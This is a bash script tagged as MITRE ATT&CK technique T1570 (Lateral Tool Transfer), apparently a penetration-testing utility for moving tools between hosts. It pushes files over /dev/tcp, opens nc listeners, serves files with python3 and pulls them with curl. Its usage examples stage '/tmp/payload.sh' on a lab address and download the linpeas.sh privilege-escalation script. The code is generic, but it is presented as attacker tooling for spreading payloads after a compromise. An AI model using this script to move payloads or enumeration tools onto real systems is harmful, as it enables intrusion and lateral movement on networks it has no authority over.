#!/usr/bin/env bash
# ATT&CK: T1570 - Lateral Tool Transfer
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") <mode> [options]

Modes:
  send  <file> <host> <port>    Push file via /dev/tcp
                                Receiver needs: nc -lvnp <port> > <outfile>
                                            or: bash tcp_transfer.sh recv <port> <outfile>

  recv  <port> <outfile>        Receive file via nc listener
                                Requires nc on this host

  serve <file> [port]           Serve a file over HTTP (default port: 8080)
                                Requires python3 on this host
                                Receiver downloads with: curl http://<host>:<port>/<file>

  fetch <url> <outfile>         Pull a file via curl (fully native, no extra deps)

Examples:
  # Push a file to receiver
  bash tcp_transfer.sh send /tmp/payload.sh 192.168.56.20 4444

  # On the receiver side (listen before sending)
  bash tcp_transfer.sh recv 4444 /tmp/payload.sh

  # Serve current directory over HTTP
  bash tcp_transfer.sh serve /tmp/tools 8080

  # Pull from an HTTP server
  bash tcp_transfer.sh fetch http://192.168.56.10:8080/linpeas.sh /tmp/linpeas.sh
EOF
    exit 1
}

[[ $# -lt 2 ]] && usage

MODE=$1
shift

send_file() {
    local file=$1 host=$2 port=$3
    [[ -f "$file" ]] || { echo -e "${RED}[-] File not found: $file${RESET}" >&2; exit 2; }
    local size
    size=$(wc -c < "$file")
    echo -e "${YELLOW}[*] Sending $file ($size bytes) → $host:$port${RESET}"
    cat "$file" > /dev/tcp/"$host"/"$port"
    echo -e "${GREEN}[+] Transfer complete${RESET}"
}

recv_file() {
    local port=$1 outfile=$2
    command -v nc &>/dev/null || { echo -e "${RED}[-] nc not available — use 'fetch' mode or install netcat${RESET}" >&2; exit 2; }
    echo -e "${YELLOW}[*] Listening on port $port → $outfile${RESET}"
    nc -lvnp "$port" > "$outfile"
    echo -e "${GREEN}[+] Received: $outfile ($(wc -c < "$outfile") bytes)${RESET}"
}

serve_file() {
    local target=$1 port=${2:-8080}
    command -v python3 &>/dev/null || { echo -e "${RED}[-] python3 not available${RESET}" >&2; exit 2; }

    if [[ -d "$target" ]]; then
        echo -e "${YELLOW}[*] Serving directory $target on port $port${RESET}"
        ( cd "$target" && python3 -m http.server "$port" )
    else
        [[ -f "$target" ]] || { echo -e "${RED}[-] File not found: $target${RESET}" >&2; exit 2; }
        local dir filename
        dir=$(dirname "$target")
        filename=$(basename "$target")
        echo -e "${YELLOW}[*] Serving $filename on port $port${RESET}"
        echo -e "${YELLOW}[*] Receiver:  curl http://\$(hostname -I | awk '{print \$1}'):$port/$filename -o $filename${RESET}"
        ( cd "$dir" && python3 -m http.server "$port" )
    fi
}

fetch_file() {
    local url=$1 outfile=$2
    echo -e "${YELLOW}[*] Fetching $url → $outfile${RESET}"
    curl -fsSL --output "$outfile" "$url"
    echo -e "${GREEN}[+] Saved: $outfile ($(wc -c < "$outfile") bytes)${RESET}"
}

case $MODE in
    send)
        [[ $# -eq 3 ]] || { echo -e "${RED}[-] send requires: <file> <host> <port>${RESET}" >&2; usage; }
        send_file "$1" "$2" "$3"
        ;;
    recv)
        [[ $# -eq 2 ]] || { echo -e "${RED}[-] recv requires: <port> <outfile>${RESET}" >&2; usage; }
        recv_file "$1" "$2"
        ;;
    serve)
        [[ $# -ge 1 ]] || { echo -e "${RED}[-] serve requires: <file|dir> [port]${RESET}" >&2; usage; }
        serve_file "$1" "${2:-8080}"
        ;;
    fetch)
        [[ $# -eq 2 ]] || { echo -e "${RED}[-] fetch requires: <url> <outfile>${RESET}" >&2; usage; }
        fetch_file "$1" "$2"
        ;;
    -h|--help)
        usage
        ;;
    *)
        echo -e "${RED}[-] Unknown mode: $MODE${RESET}" >&2
        usage
        ;;
esac
